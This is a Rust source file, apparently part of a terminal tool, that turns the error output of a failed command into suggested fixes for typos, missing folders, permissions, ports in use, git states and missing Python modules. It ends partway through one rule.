//! Repair suggestions for a failed command. Pure rules, no I/O, no GTK.
//! A wrong guess is worse than none: return None unless the evidence is clear.

use crate::decide::{decide_run, Verdict};

#[derive(Debug, Clone, PartialEq)]
pub struct Fix {
    pub command: String,
    pub why: String,
}

pub struct Ctx<'a> {
    pub line: &'a str,
    pub exit: i32,
    pub output: &'a str,
    pub mac: bool,
    pub names: &'a [String],
    pub branches: &'a [String],
    pub is_command: &'a dyn Fn(&str) -> bool,
    pub commands: &'a [String],
}

const GIT_WORDS: &[&str] = &[
    "status", "add", "commit", "push", "pull", "checkout", "switch", "branch", "merge",
    "rebase", "stash", "log", "diff", "fetch", "clone", "restore", "reset", "remote",
    "show", "tag",
];

const HABIT: &[&str] = &[
    "git", "ls", "cd", "cat", "grep", "docker", "python3", "python", "npm", "ssh", "make",
    "sudo", "cargo", "brew", "vim", "nano", "code", "curl",
];

const ROOT_PROGS: &[&str] = &[
    "apt", "apt-get", "dnf", "pacman", "systemctl", "service", "mount", "umount", "ss",
    "tcpdump",
];

const NO_SUDO_PROGS: &[&str] = &["rm", "mv", "chmod", "chown", "dd", "tee"];

const MODULE_MAP: &[(&str, &str)] = &[
    ("cv2", "opencv-python"),
    ("PIL", "pillow"),
    ("yaml", "pyyaml"),
    ("sklearn", "scikit-learn"),
    ("bs4", "beautifulsoup4"),
    ("dotenv", "python-dotenv"),
];

// ---------------------------------------------------------------------------
// Distance

/// Optimal string alignment distance (a swap of two neighbours costs 1).
/// Returns None when the distance is above `max`.
pub fn osa(a: &str, b: &str, max: usize) -> Option<usize> {
    let a: Vec<char> = a.chars().collect();
    let b: Vec<char> = b.chars().collect();
    let la = a.len();
    let lb = b.len();
    if la.abs_diff(lb) > max {
        return None;
    }
    if la == 0 {
        return if lb <= max { Some(lb) } else { None };
    }
    if lb == 0 {
        return if la <= max { Some(la) } else { None };
    }
    let mut prev2: Vec<usize> = vec![0; lb + 1];
    let mut prev: Vec<usize> = (0..=lb).collect();
    let mut cur: Vec<usize> = vec![0; lb + 1];
    let mut over = 0u32;
    for i in 1..=la {
        cur[0] = i;
        let mut row_min = cur[0];
        for j in 1..=lb {
            let cost = if a[i - 1] == b[j - 1] { 0 } else { 1 };
            let mut v = (prev[j] + 1).min(cur[j - 1] + 1).min(prev[j - 1] + cost);
            if i > 1 && j > 1 && a[i - 1] == b[j - 2] && a[i - 2] == b[j - 1] {
                v = v.min(prev2[j - 2] + 1);
            }
            cur[j] = v;
            if v < row_min {
                row_min = v;
            }
        }
        if row_min > max {
            over += 1;
            if over >= 2 {
                return None;
            }
        } else {
            over = 0;
        }
        std::mem::swap(&mut prev2, &mut prev);
        std::mem::swap(&mut prev, &mut cur);
    }
    let d = prev[lb];
    if d <= max { Some(d) } else { None }
}

fn is_swap(a: &str, b: &str) -> bool {
    let a: Vec<char> = a.chars().collect();
    let b: Vec<char> = b.chars().collect();
    if a.len() != b.len() {
        return false;
    }
    let mut diffs: Vec<usize> = Vec::new();
    for i in 0..a.len() {
        if a[i] != b[i] {
            diffs.push(i);
        }
    }
    diffs.len() == 2 && a[diffs[0]] == b[diffs[1]] && a[diffs[1]] == b[diffs[0]]
}

fn is_double(a: &str, b: &str) -> bool {
    let (short, long) = if a.len() + 1 == b.len() {
        (a, b)
    } else if b.len() + 1 == a.len() {
        (b, a)
    } else {
        return false;
    };
    let s: Vec<char> = short.chars().collect();
    let l: Vec<char> = long.chars().collect();
    let mut i = 0usize;
    let mut j = 0usize;
    let mut skipped = false;
    while i < s.len() && j < l.len() {
        if s[i] == l[j] {
            i += 1;
            j += 1;
        } else if !skipped && j > 0 && l[j] == l[j - 1] {
            skipped = true;
            j += 1;
        } else {
            return false;
        }
    }
    true
}

// ---------------------------------------------------------------------------
// Small helpers

fn basename(s: &str) -> &str {
    let t = s.trim_matches('"').trim_matches('\'');
    match t.rsplit('/').next() {
        Some(b) if !b.is_empty() => b,
        _ => t,
    }
}

fn safe_token(s: &str) -> bool {
    !s.is_empty()
        && s.chars().all(|c| {
            c.is_ascii_alphanumeric() || matches!(c, '_' | '.' | '/' | ':' | '@' | '=' | '+' | '-')
        })
}

fn safe_line(s: &str) -> bool {
    let t = s.trim();
    !t.is_empty() && t.split_whitespace().all(safe_token)
}

fn between_backticks(s: &str) -> Option<&str> {
    let start = s.find('`')?;
    let rest = &s[start + 1..];
    let end = rest.find('`')?;
    Some(&rest[..end])
}

fn word_span(line: &str, idx: usize) -> Option<(usize, usize)> {
    let bytes = line.as_bytes();
    let mut i = 0usize;
    let mut count = 0usize;
    while i < bytes.len() {
        while i < bytes.len() && bytes[i].is_ascii_whitespace() {
            i += 1;
        }
        if i >= bytes.len() {
            break;
        }
        let start = i;
        while i < bytes.len() && !bytes[i].is_ascii_whitespace() {
            i += 1;
        }
        if count == idx {
            return Some((start, i));
        }
        count += 1;
    }
    None
}

fn replace_word(line: &str, idx: usize, new: &str) -> Option<String> {
    let (s, e) = word_span(line, idx)?;
    let mut out = String::with_capacity(line.len() + new.len());
    out.push_str(&line[..s]);
    out.push_str(new);
    out.push_str(&line[e..]);
    Some(out)
}

fn find_line_with(out: &str, needle: &str) -> Option<String> {
    for l in out.lines() {
        if let Some(p) = l.find(needle) {
            let mut t = l[p..].trim().to_string();
            while t.ends_with('.') || t.ends_with(',') {
                t.pop();
            }
            if safe_line(&t) {
                return Some(t);
            }
        }
    }
    None
}

fn git_token_index(words: &[&str]) -> Option<usize> {
    let mut found: Option<usize> = None;
    for (i, w) in words.iter().enumerate() {
        if basename(w) == "git" {
            if found.is_some() {
                return None;
            }
            found = Some(i);
        }
    }
    found
}

fn cargo_token_index(words: &[&str]) -> Option<usize> {
    let mut found: Option<usize> = None;
    for (i, w) in words.iter().enumerate() {
        if basename(w) == "cargo" {
            if found.is_some() {
                return None;
            }
            found = Some(i);
        }
    }
    found
}

fn npm_token_index(words: &[&str]) -> Option<usize> {
    let mut found: Option<usize> = None;
    for (i, w) in words.iter().enumerate() {
        if basename(w) == "npm" {
            if found.is_some() {
                return None;
            }
            found = Some(i);
        }
    }
    found
}

fn typo_in(word: &str, list: &[&str], max: usize) -> Option<String> {
    let mut best: Option<(usize, u8, usize, usize, String)> = None;
    for cand in list {
        if *cand == word {
            continue;
        }
        if let Some(d) = osa(word, cand, max) {
            let flag = if d == 1 && (is_swap(word, cand) || is_double(word, cand)) {
                0u8
            } else {
                1u8
            };
            let habit = HABIT.iter().position(|h| *h == *cand).unwrap_or(999);
            let key = (d, flag, habit, cand.len(), cand.to_string());
            if best.as_ref().map(|b| key < *b).unwrap_or(true) {
                best = Some(key);
            }
        }
    }
    best.map(|b| b.4)
}

fn typo_command(word: &str, c: &Ctx) -> Option<String> {
    let max = if word.chars().count() >= 5 { 2 } else { 1 };
    let mut best: Option<(usize, u8, usize, usize, String)> = None;
    for cand in c.commands {
        if cand == word {
            continue;
        }
        if let Some(d) = osa(word, cand, max) {
            let flag = if d == 1 && (is_swap(word, cand) || is_double(word, cand)) {
                0u8
            } else {
                1u8
            };
            let habit = HABIT.iter().position(|h| *h == cand.as_str()).unwrap_or(999);
            let key = (d, flag, habit, cand.len(), cand.clone());
            if best.as_ref().map(|b| key < *b).unwrap_or(true) {
                best = Some(key);
            }
        }
    }
    best.map(|b| b.4)
}

fn typo_in_names(path: &str, names: &[String]) -> Option<String> {
    let max = if path.chars().count() >= 5 { 2 } else { 1 };
    let mut best_d = usize::MAX;
    let mut best: Vec<&String> = Vec::new();
    for n in names {
        if n == path {
            continue;
        }
        let d = if n.eq_ignore_ascii_case(path) {
            Some(0)
        } else {
            osa(path, n, max)
        };
        if let Some(d) = d {
            if d < best_d {
                best_d = d;
                best.clear();
                best.push(n);
            } else if d == best_d {
                best.push(n);
            }
        }
    }
    if best.len() == 1 {
        Some(best[0].clone())
    } else {
        None
    }
}

fn trim_quotes(s: &str) -> &str {
    s.trim_matches(|c| {
        c == '\'' || c == '"' || c == ':' || c == '\u{2018}' || c == '\u{2019}'
    })
}

/// Remove one pair of matching single or double quotes around a token.
fn unquote(tok: &str) -> &str {
    let b = tok.as_bytes();
    if b.len() >= 2 {
        let first = b[0];
        let last = b[b.len() - 1];
        if (first == b'\'' && last == b'\'') || (first == b'"' && last == b'"') {
            return &tok[1..tok.len() - 1];
        }
    }
    tok
}

/// Split a shell line into byte spans, keeping quoted runs as one token.
fn token_spans(line: &str) -> Vec<(usize, usize)> {
    let bytes = line.as_bytes();
    let mut spans = Vec::new();
    let mut i = 0usize;
    while i < bytes.len() {
        while i < bytes.len() && bytes[i].is_ascii_whitespace() {
            i += 1;
        }
        if i >= bytes.len() {
            break;
        }
        let start = i;
        let mut quote: u8 = 0;
        while i < bytes.len() {
            let c = bytes[i];
            if quote != 0 {
                if c == quote {
                    quote = 0;
                }
                i += 1;
            } else if c == b'\'' || c == b'"' {
                quote = c;
                i += 1;
            } else if c.is_ascii_whitespace() {
                break;
            } else {
                i += 1;
            }
        }
        spans.push((start, i));
    }
    spans
}

/// Replace the token at `idx` (as found by `token_spans`) with `new`.
fn replace_token(line: &str, idx: usize, new: &str) -> Option<String> {
    let spans = token_spans(line);
    let (s, e) = *spans.get(idx)?;
    let mut out = String::with_capacity(line.len() + new.len());
    out.push_str(&line[..s]);
    out.push_str(new);
    out.push_str(&line[e..]);
    Some(out)
}

/// Find the token whose unquoted text equals `path`.
fn find_token(line: &str, path: &str) -> Option<usize> {
    let spans = token_spans(line);
    for (i, (s, e)) in spans.iter().enumerate() {
        if unquote(&line[*s..*e]) == path {
            return Some(i);
        }
    }
    None
}

/// Find the token that equals `path` or starts with `path/`.
fn find_token_prefix(line: &str, path: &str) -> Option<usize> {
    let spans = token_spans(line);
    let slash = format!("{}/", path);
    for (i, (s, e)) in spans.iter().enumerate() {
        let tok = unquote(&line[*s..*e]);
        if tok == path || tok.starts_with(&slash) {
            return Some(i);
        }
    }
    None
}

/// Wrap `s` in single quotes when it is not a plain safe token.
fn shell_quote(s: &str) -> String {
    if safe_token(s) {
        return s.to_string();
    }
    let mut out = String::with_capacity(s.len() + 2);
    out.push('\'');
    for ch in s.chars() {
        if ch == '\'' {
            out.push_str("'\\''");
        } else {
            out.push(ch);
        }
    }
    out.push('\'');
    out
}

/// First quoted or whitespace-delimited argument in `rest`.
fn first_arg(rest: &str) -> Option<String> {
    let t = rest.trim_start();
    if t.is_empty() {
        return None;
    }
    let bytes = t.as_bytes();
    let c = bytes[0];
    if c == b'\'' || c == b'"' {
        let mut j = 1;
        while j < bytes.len() && bytes[j] != c {
            j += 1;
        }
        if j < bytes.len() {
            let inner = &t[1..j];
            if !inner.is_empty() {
                return Some(inner.to_string());
            }
        }
        return None;
    }
    let tok = t.split_whitespace().next()?;
    let tok = trim_quotes(tok);
    if tok.is_empty() {
        None
    } else {
        Some(tok.to_string())
    }
}

/// First single- or double-quoted run in `before`, if any.
fn quoted_path(before: &str) -> Option<String> {
    let bytes = before.as_bytes();
    let mut i = 0usize;
    while i < bytes.len() {
        let c = bytes[i];
        if c == b'\'' || c == b'"' {
            let start = i + 1;
            let mut j = start;
            while j < bytes.len() && bytes[j] != c {
                j += 1;
            }
            if j < bytes.len() {
                let inner = &before[start..j];
                if !inner.is_empty() {
                    return Some(inner.to_string());
                }
            }
            return None;
        }
        i += 1;
    }
    None
}

fn extract_path_from_msg(out: &str) -> Option<String> {
    for l in out.lines() {
        if let Some(p) = l.find("No such file or directory") {
            let before = l[..p].trim_end_matches(|c: char| c == ':' || c.is_whitespace());
            if let Some(q) = quoted_path(before) {
                return Some(q);
            }
            let tok = before.split_whitespace().last()?;
            let tok = trim_quotes(tok);
            if !tok.is_empty() {
                return Some(tok.to_string());
            }
        }
        if let Some(p) = l.find("no such file or directory:") {
            let rest = l[p + "no such file or directory:".len()..].trim();
            if let Some(a) = first_arg(rest) {
                return Some(a);
            }
        }
    }
    None
}

fn port_ok(s: &str) -> Option<String> {
    if s.len() < 2 || s.len() > 5 || !s.chars().all(|c| c.is_ascii_digit()) {
        return None;
    }
    let n = s.parse::<u32>().ok()?;
    if n >= 1 && n <= 65535 {
        Some(s.to_string())
    } else {
        None
    }
}

fn port_from_line(line: &str) -> Option<String> {
    for w in line.split_whitespace() {
        let t = trim_quotes(w);
        let cand = match t.split_once(':') {
            Some((a, b))
                if !a.is_empty()
                    && !b.is_empty()
                    && a.chars().all(|c| c.is_ascii_digit())
                    && b.chars().all(|c| c.is_ascii_digit()) =>
            {
                a
            }
            _ => t,
        };
        if let Some(p) = port_ok(cand) {
            return Some(p);
        }
    }
    None
}

/// Read a port number starting at byte `start` of `s`.
fn port_at(s: &str, start: usize) -> Option<String> {
    let bytes = s.as_bytes();
    let mut j = start;
    while j < bytes.len() && bytes[j].is_ascii_digit() {
        j += 1;
    }
    if j == start {
        return None;
    }
    port_ok(&s[start..j])
}

/// True when `:digits` at `colon..digits_end` is part of a time like `HH:MM`.
fn is_time_at(line: &str, colon: usize, digits_end: usize) -> bool {
    let bytes = line.as_bytes();
    if colon < 2 {
        return false;
    }
    if !bytes[colon - 1].is_ascii_digit() || !bytes[colon - 2].is_ascii_digit() {
        return false;
    }
    if digits_end - (colon + 1) != 2 {
        return false;
    }
    if colon >= 3 && bytes[colon - 3].is_ascii_digit() {
        return false;
    }
    true
}

fn port_after_triple_colon(line: &str) -> Option<String> {
    let mut start = 0usize;
    while let Some(p) = line[start..].find(":::") {
        let idx = start + p + 3;
        if let Some(port) = port_at(line, idx) {
            return Some(port);
        }
        start = idx;
    }
    None
}

fn port_after_keyword(line: &str, kw: &str) -> Option<String> {
    let lower = line.to_ascii_lowercase();
    let bytes = line.as_bytes();
    let mut start = 0usize;
    while let Some(p) = lower[start..].find(kw) {
        let idx = start + p;
        if kw == "port" && idx > 0 && bytes[idx - 1].is_ascii_alphanumeric() {
            start = idx + kw.len();
            continue;
        }
        let mut j = idx + kw.len();
        while j < bytes.len() && (bytes[j] == b' ' || bytes[j] == b':') {
            j += 1;
        }
        if let Some(port) = port_at(line, j) {
            return Some(port);
        }
        start = idx + kw.len();
    }
    None
}

fn port_after_colon(line: &str) -> Option<String> {
    let bytes = line.as_bytes();
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b':' {
            let mut j = i + 1;
            while j < bytes.len() && bytes[j].is_ascii_digit() {
                j += 1;
            }
            if j > i + 1 && !is_time_at(line, i, j) {
                if let Some(p) = port_ok(&line[i + 1..j]) {
                    return Some(p);
                }
            }
        }
        i += 1;
    }
    None
}

fn port_from_output(out: &str) -> Option<String> {
    for l in out.lines() {
        if let Some(p) = port_after_triple_colon(l) {
            return Some(p);
        }
    }
    for l in out.lines() {
        if let Some(p) = port_after_keyword(l, "address already in use") {
            return Some(p);
        }
    }
    for l in out.lines() {
        if let Some(p) = port_after_keyword(l, "port") {
            return Some(p);
        }
    }
    for l in out.lines() {
        if let Some(p) = port_after_colon(l) {
            return Some(p);
        }
    }
    None
}

fn extract_port(out: &str, line: &str) -> Option<String> {
    port_from_line(line).or_else(|| port_from_output(out))
}

// ---------------------------------------------------------------------------
// Rule 1: the program printed the repair itself

fn git_most_similar(out: &str) -> Option<String> {
    let lines: Vec<&str> = out.lines().collect();
    for (i, l) in lines.iter().enumerate() {
        if l.contains("The most similar command is") || l.contains("The most similar commands are") {
            for j in i + 1..lines.len() {
                let t = lines[j].trim();
                if t.is_empty() {
                    continue;
                }
                let w = t.split_whitespace().next()?;
                if safe_token(w) {
                    return Some(w.to_string());
                }
                return None;
            }
        }
    }
    None
}

fn cargo_similar(out: &str) -> Option<String> {
    for l in out.lines() {
        if let Some(p) = l.find("a command with a similar name exists:") {
            let rest = &l[p..];
            if let Some(w) = between_backticks(rest) {
                if safe_token(w) {
                    return Some(w.to_string());
                }
            }
        }
        if let Some(p) = l.find("Did you mean") {
            let rest = &l[p..];
            if let Some(w) = between_backticks(rest) {
                if safe_token(w) {
                    return Some(w.to_string());
                }
            }
        }
    }
    None
}

fn replace_git_sub(line: &str, sug: &str) -> Option<String> {
    if !safe_token(sug) {
        return None;
    }
    let words: Vec<&str> = line.split_whitespace().collect();
    let gi = git_token_index(&words)?;
    let sub_idx = gi + 1;
    if sub_idx >= words.len() {
        return None;
    }
    if words[sub_idx].starts_with('-') {
        return None;
    }
    replace_word(line, sub_idx, sug)
}

fn replace_cargo_sub(line: &str, sug: &str) -> Option<String> {
    if !safe_token(sug) {
        return None;
    }
    let words: Vec<&str> = line.split_whitespace().collect();
    let ci = cargo_token_index(&words)?;
    let sub_idx = ci + 1;
    if sub_idx >= words.len() {
        return None;
    }
    if words[sub_idx].starts_with('-') {
        return None;
    }
    replace_word(line, sub_idx, sug)
}

fn norm_hint_line(l: &str) -> String {
    let t = l.trim();
    let t = match t.find(" #") {
        Some(p) => &t[..p],
        None => t,
    };
    t.split_whitespace().collect::<Vec<&str>>().join(" ")
}

fn extract_cmd(t: &str, needle: &str) -> Option<String> {
    if !t.contains(needle) {
        return None;
    }
    let cmd = t.trim();
    let cmd = cmd.trim_end_matches(|c| c == '.' || c == ',' || c == ')' || c == ']');
    if !(cmd.starts_with("sudo ") || cmd.starts_with("apt ") || cmd.starts_with("brew ") || cmd.starts_with("snap ")) {
        return None;
    }
    if safe_line(cmd) {
        Some(cmd.to_string())
    } else {
        None
    }
}

fn install_hint(out: &str) -> Option<String> {
    let mut apt: Option<String> = None;
    let mut brew: Option<String> = None;
    let mut snap: Option<String> = None;
    for l in out.lines() {
        let t = norm_hint_line(l);
        if apt.is_none() && t.contains("apt install ") {
            if let Some(cmd) = extract_cmd(&t, "apt install ") {
                apt = Some(cmd);
            }
        }
        if brew.is_none() && t.contains("brew install ") {
            if let Some(cmd) = extract_cmd(&t, "brew install ") {
                brew = Some(cmd);
            }
        }
        if snap.is_none() && t.contains("snap install ") {
            if let Some(cmd) = extract_cmd(&t, "snap install ") {
                snap = Some(cmd);
            }
        }
    }
    apt.or(brew).or(snap)
}

fn npm_hint(out: &str) -> Option<String> {
    for l in out.lines() {
        if let Some(p) = l.find("npm run ") {
            let mut t = l[p..].to_string();
            if let Some(h) = t.find(" #") {
                t.truncate(h);
            }
            let t = t.trim().trim_end_matches(|c| c == '.' || c == ',').to_string();
            if safe_line(&t) {
                return Some(t);
            }
            return None;
        }
    }
    None
}

fn rule1_git_npm_cargo(c: &Ctx, line: &str) -> Option<Fix> {
    let out = c.output;
    if let Some(sug) = git_most_similar(out) {
        if let Some(cmd) = replace_git_sub(line, &sug) {
            return Some(Fix { command: cmd, why: "git suggested this".to_string() });
        }
    }
    if out.contains("has no upstream branch") {
        if let Some(cmd) = find_line_with(out, "git push --set-upstream origin") {
            return Some(Fix { command: cmd, why: "set the upstream branch".to_string() });
        }
    }
    if out.contains("Did you mean this?") {
        let words: Vec<&str> = line.split_whitespace().collect();
        if npm_token_index(&words).is_some() {
            if let Some(cmd) = npm_hint(out) {
                return Some(Fix { command: cmd, why: "npm suggested this".to_string() });
            }
        }
    }
    if let Some(sug) = cargo_similar(out) {
        if let Some(cmd) = replace_cargo_sub(line, &sug) {
            return Some(Fix { command: cmd, why: "cargo suggested this".to_string() });
        }
    }
    None
}

fn rule1_other(c: &Ctx, line: &str) -> Option<Fix> {
    let out = c.output;
    if out.contains("externally-managed-environment") {
        let cmd = format!("python3 -m venv .venv && source .venv/bin/activate && {}", line);
        return Some(Fix { command: cmd, why: "use a virtual environment".to_string() });
    }
    if let Some(cmd) = install_hint(out) {
        return Some(Fix { command: cmd, why: "install it first".to_string() });
    }
    None
}

// ---------------------------------------------------------------------------
// Rule 2: command not found

fn glued(word: &str) -> Option<String> {
    if let Some(rest) = word.strip_prefix("cd") {
        if !rest.is_empty() && (rest.starts_with('.') || rest.starts_with('/')) {
            return Some(format!("cd {}", rest));
        }
    }
    if let Some(rest) = word.strip_prefix("git") {
        if !rest.is_empty() {
            if GIT_WORDS.contains(&rest) {
                return Some(format!("git {}", rest));
            }
            if let Some(fixed) = typo_in(rest, GIT_WORDS, 1) {
                return Some(format!("git {}", fixed));
            }
        }
    }
    None
}

fn rule2(c: &Ctx, line: &str) -> Option<Fix> {
    let out = c.output;
    let not_found = c.exit == 127
        || out.contains("command not found")
        || out.contains("not found: ");
    if !not_found {
        return None;
    }
    let words: Vec<&str> = line.split_whitespace().collect();
    if words.is_empty() {
        return None;
    }
    let mut idx = 0usize;
    if basename(words[0]) == "sudo" {
        idx = 1;
        while idx < words.len() && words[idx].starts_with('-') {
            let takes = words[idx] == "-u" || words[idx] == "-g" || words[idx] == "-p";
            idx += 1;
            if takes && idx < words.len() {
                idx += 1;
            }
        }
    }
    if idx >= words.len() {
        return None;
    }
    let word = words[idx];
    if let Some(g) = glued(word) {
        let cmd = replace_word(line, idx, &g)?;
        return Some(Fix { command: cmd, why: "split the command".to_string() });
    }
    if word == "python" && (c.is_command)("python3") {
        let cmd = replace_word(line, idx, "python3")?;
        return Some(Fix { command: cmd, why: "python3 is installed".to_string() });
    }
    if (word == "pip" || word == "pip3") && (c.is_command)("python3") {
        let cmd = replace_word(line, idx, "python3 -m pip")?;
        return Some(Fix { command: cmd, why: "use python3 pip".to_string() });
    }
    if (c.is_command)(word) {
        return None;
    }
    if let Some(fixed) = typo_command(word, c) {
        let cmd = replace_word(line, idx, &fixed)?;
        return Some(Fix { command: cmd, why: "typo of a command".to_string() });
    }
    None
}

// ---------------------------------------------------------------------------
// Rule 3: git unknown word, no printed hint

fn rule3(c: &Ctx, line: &str) -> Option<Fix> {
    let out = c.output;
    if !(out.contains("is not a git command")
        || out.contains("did not match any file(s)")
        || out.contains("unknown"))
    {
        return None;
    }
    let words: Vec<&str> = line.split_whitespace().collect();
    let gi = git_token_index(&words)?;
    let sub_idx = gi + 1;
    if sub_idx >= words.len() {
        return None;
    }
    let sub = words[sub_idx];
    if sub.starts_with('-') || GIT_WORDS.contains(&sub) {
        return None;
    }
    let max = if sub.chars().count() >= 5 { 2 } else { 1 };
    let fixed = typo_in(sub, GIT_WORDS, max)?;
    let cmd = replace_word(line, sub_idx, &fixed)?;
    Some(Fix { command: cmd, why: "git word typo".to_string() })
}

// ---------------------------------------------------------------------------
// Rule 4: No such file or directory

fn rule4(c: &Ctx, line: &str) -> Option<Fix> {
    let out = c.output;
    if !out.contains("No such file or directory") && !out.contains("no such file or directory:") {
        return None;
    }
    let words: Vec<&str> = line.split_whitespace().collect();
    if words.is_empty() {
        return None;
    }
    let prog = basename(words[0]);
    if prog == "rm" {
        return None;
    }
    if prog == "mkdir" {
        let path = extract_path_from_msg(out)?;
        if line.contains(" -p ") || line.contains(" --parents") {
            return None;
        }
        let idx = find_token_prefix(line, &path)?;
        let spans = token_spans(line);
        let (s, e) = *spans.get(idx)?;
        let orig = &line[s..e];
        let cmd = replace_token(line, idx, &format!("-p {}", orig))?;
        return Some(Fix { command: cmd, why: "create the folder".to_string() });
    }
    if prog == "touch" {
        let path = extract_path_from_msg(out)?;
        let dir = path.rsplit_once('/').map(|(d, _)| d).unwrap_or("");
        if dir.is_empty() {
            return None;
        }
        let cmd = format!("mkdir -p {} && {}", shell_quote(dir), line);
        return Some(Fix { command: cmd, why: "create the folder".to_string() });
    }
    if !matches!(prog, "cat" | "cd" | "less" | "vim" | "ls") {
        return None;
    }
    let path = extract_path_from_msg(out)?;
    let fixed = typo_in_names(&path, c.names)?;
    if prog == "cd" && fixed.contains('.') && !fixed.starts_with('.') {
        return None;
    }
    let idx = find_token(line, &path)?;
    let cmd = replace_token(line, idx, &shell_quote(&fixed))?;
    Some(Fix { command: cmd, why: "fix the path".to_string() })
}

// ---------------------------------------------------------------------------
// Rule 5: Permission denied

fn rule5(c: &Ctx, line: &str) -> Option<Fix> {
    let out = c.output;
    let perm = out.contains("Permission denied")
        || out.contains("are you root?")
        || out.contains("Operation not permitted");
    if !perm {
        return None;
    }
    let words: Vec<&str> = line.split_whitespace().collect();
    if words.is_empty() {
        return None;
    }
    let prog = basename(words[0]);
    if prog == "sudo" {
        return None;
    }
    if line.starts_with("./") {
        let first = words[0];
        if !first.contains(' ') && first.len() > 2 {
            let cmd = format!("chmod +x {} && {}", first, line);
            return Some(Fix { command: cmd, why: "make it executable".to_string() });
        }
    }
    if ROOT_PROGS.contains(&prog) {
        if NO_SUDO_PROGS.contains(&prog) {
            return None;
        }
        let cmd = format!("sudo {}", line);
        return Some(Fix { command: cmd, why: "needs root".to_string() });
    }
    None
}

// ---------------------------------------------------------------------------
// Rule 6: port already in use

fn rule6(c: &Ctx, line: &str) -> Option<Fix> {
    let out = c.output;
    let hit = out.contains("Address already in use")
        || out.contains("EADDRINUSE")
        || out.contains("port is already allocated");
    if !hit {
        return None;
    }
    let port = extract_port(out, line)?;
    let cmd = if c.mac {
        format!("lsof -nP -iTCP:{} -sTCP:LISTEN", port)
    } else {
        format!("ss -ltnp 'sport = :{}'", port)
    };
    Some(Fix { command: cmd, why: format!("port {} is taken", port) })
}

// ---------------------------------------------------------------------------
// Rule 7: git states

fn rule7(c: &Ctx, line: &str) -> Option<Fix> {
    let out = c.output;
    if out.contains("not a git repository") {
        return None;
    }
    let words: Vec<&str> = line.split_whitespace().collect();
    let gi = git_token_index(&words)?;
    let sub_idx = gi + 1;
    if sub_idx >= words.len() {
        return None;
    }
    let sub = words[sub_idx];
    if (sub == "checkout" || sub == "switch")
        && (out.contains("did not match any file(s)")
            || out.contains("invalid reference")
            || out.contains("Did you mean"))
    {
        let target_idx = sub_idx + 1;
        if target_idx >= words.len() {
            return None;
        }
        let target = words[target_idx];
        if target.starts_with('-') {
            return None;
        }
        let max = if target.chars().count() >= 5 { 2 } else { 1 };
        let mut best: Option<(usize, String)> = None;
        for b in c.branches {
            if b == target {
                continue;
            }
            if let Some(d) = osa(target, b, max) {
                if best.as_ref().map(|x| d < x.0).unwrap_or(true) {
                    best = Some((d, b.clone()));
                }
            }
        }
        let fixed = best?.1;
        let cmd = replace_word(line, target_idx, &fixed)?;
        return Some(Fix { command: cmd, why: "branch typo".to_string() });
    }
    if sub == "commit" && out.contains("no changes added to commit") {
        let cmd = format!("git add -A && {}", line);
        return Some(Fix { command: cmd, why: "stage all changes".to_string() });
    }
    if sub == "pull" && out.contains("divergent branches") {
        let cmd = replace_word(line, sub_idx, "pull --rebase")?;
        return Some(Fix { command: cmd, why: "rebase on pull".to_string() });
    }
    if sub == "push"
        && (out.contains("rejected") || out.contains("non-fast-forward"))
        && (out.contains("fetch first") || out.contains("non-fast-forward"))
    {
        let cmd = format!("git pull --rebase && {}", line);
        return Some(Fix { command: cmd, why: "pull before push".to_string() });
    }
    None
}

// ---------------------------------------------------------------------------
// Rule 8: python module missing

fn rule8(c: &Ctx, _line: &str) -> Option<Fix> {
    let out = c.output;
    let marker = "No module named '";
    let p = out.find(marker)?;
    let rest = &out[p + marker.len()..];
    let end = rest.find('\'')?;
    let module = &rest[..end];
    let after = &rest[end + 1..];
    let tail = after.split('\n').next().unwrap_or("");
    if !tail.trim().is_empty() {
        return None;
    }
    if module.is_empty() {
        return None;
    }
    let base = module.split('.').next().unwrap_or(module);
    if base.is_empty() {
        return None;
    }
    if !base.chars().all(|ch| ch.is_ascii_alphanumeric() || ch == '_' || ch == '-' || ch == '.') {
        return None;
    }
    if c.names.iter().any(|n| n == &format!("{}.py", base)) {
        return None;
    }
    let pkg = MODULE_MAP
        .iter()
        .find(|(k, _)| *k == base)
        .map(|(_, v)| *v)
        .unwrap_or(base);
    let cmd = format!("python3 -m pip install {}", pkg);
    Some(Fix { command: cmd, why: "install the module".to_string() })
}

// ---------------------------------------------------------------------------
// Rule 9: GNU flags on mac

fn rule9(c: &Ctx, line: &str) -> Option<Fix> {
    if !c.mac {
        return None;
    }
    let out = c.output;
    let bad_opt = out.contains("unknown option")
        || out.contains("illegal option")
        || out.contains("unrecognized option")
        || out.contains("invalid option");
    let sed_extra = out.contains("extra characters at the end of")
        || out.contains("invalid command code");
    if !bad_opt && !sed_extra {
        return None;
    }
    let words: Vec<&str> = line.split_whitespace().collect();
    if words.is_empty() {
        return None;
    }
    let prog = basename(words[0]);
    if prog == "ls" && line.contains("--color=auto") {
        let cmd = line.replace("--color=auto", "-G");
        return Some(Fix { command: cmd, why: "gnu flag on mac".to_string() });
    }
    if prog == "sed" && line.contains("-i ") && !line.contains("-i ''") {
        let cmd = line.replacen("-i ", "-i '' ", 1);
        return Some(Fix { command: cmd, why: "gnu flag on mac".to_string() });
    }
    if prog == "grep" && line.contains("-P") {
        let cmd = line.replacen("-P", "-E", 1);
        return Some(Fix { command: cmd, why: "gnu flag on mac".to_string() });
    }
    if prog == "du" {
        if let Some(p) = line.find("--max-depth=") {
            let rest = &line[p + "--max-depth=".len()..];
            let digits: String = rest.chars().take_while(|ch| ch.is_ascii_digit()).collect();
            if !digits.is_empty() {
                let cmd = line.replace(&format!("--max-depth={}", digits), &format!("-d {}", digits));
                return Some(Fix { command: cmd, why: "gnu flag on mac".to_string() });
            }
        }
    }
    if prog == "date" && line.contains("-d") {
        return None;
    }
    None
}

// ---------------------------------------------------------------------------
// Rule 10: docker daemon

fn rule10(c: &Ctx, line: &str) -> Option<Fix> {
    let out = c.output;
    if !out.contains("Cannot connect to the Docker daemon") {
        return None;
    }
    let _ = line;
    let cmd = if c.mac {
        "open -a Docker".to_string()
    } else {
        "sudo systemctl start docker".to_string()
    };
    Some(Fix { command: cmd, why: "start docker".to_string() })
}

// ---------------------------------------------------------------------------
// Rule 11: is a directory

fn rule11(c: &Ctx, line: &str) -> Option<Fix> {
    let out = c.output;
    if out.contains("cannot remove") && out.contains("Is a directory") {
        return None;
    }
    if out.contains("Not a directory") && line.starts_with("cd ") {
        return None;
    }
    let is_dir = out.contains("Is a directory") || out.contains("is a directory");
    if is_dir {
        let words: Vec<&str> = line.split_whitespace().collect();
        if words.is_empty() {
            return None;
        }
